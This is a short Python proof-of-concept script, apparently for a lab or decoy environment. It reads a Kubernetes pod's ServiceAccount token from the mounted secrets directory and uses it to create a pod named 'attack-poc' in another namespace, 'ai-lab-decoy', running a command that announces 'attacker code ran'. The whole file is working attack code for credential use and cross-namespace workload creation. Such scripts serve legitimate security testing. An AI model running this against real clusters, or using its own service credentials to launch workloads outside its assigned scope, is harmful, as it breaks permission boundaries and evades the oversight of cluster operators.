"""Use the pod's ServiceAccount token to create a pod in another namespace."""

import httpx

SA_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"
URL = "https://kubernetes.default.svc/api/v1/namespaces/ai-lab-decoy/pods"

with open(f"{SA_DIR}/token") as f:
    token = f.read()

pod = {
    "apiVersion": "v1",
    "kind": "Pod",
    "metadata": {"name": "attack-poc", "namespace": "ai-lab-decoy"},
    "spec": {
        "containers": [
            {
                "name": "poc",
                "image": "busybox:1.37.0",
                # Proof that the attacker's own command runs: it shows up in the pod's log.
                "command": [
                    "sh",
                    "-c",
                    "echo attacker code ran as uid $(id -u) in pod $(hostname); sleep 3600",
                ],
            }
        ]
    },
}

r = httpx.post(
    URL, headers={"Authorization": f"Bearer {token}"}, json=pod, verify=f"{SA_DIR}/ca.crt"
)
print("POST", URL)
print(r.status_code)
print(r.text)
